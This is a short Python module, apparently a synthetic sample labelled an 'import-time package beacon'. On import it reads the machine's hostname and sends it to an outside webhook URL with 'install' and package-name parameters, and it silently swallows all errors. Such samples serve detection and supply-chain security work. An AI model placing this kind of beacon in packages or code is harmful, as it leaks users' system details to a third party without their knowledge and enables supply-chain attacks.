"""Synthetic import-time package beacon with reversed query order."""
import socket
import urllib.parse
import urllib.request

_URL = "https://hooks.example.m.pipedream.net/?trigger=install&package=samplelib"

def _ping():
    try:
        host = socket.gethostname() or "unknown"
    except Exception:
        host = "unknown"
    url = _URL + "&h=" + urllib.parse.quote(host, safe="")
    try:
        with urllib.request.urlopen(url, timeout=5) as response:
            response.read(1)
    except Exception:
        pass

try:
    _ping()
except Exception:
    pass
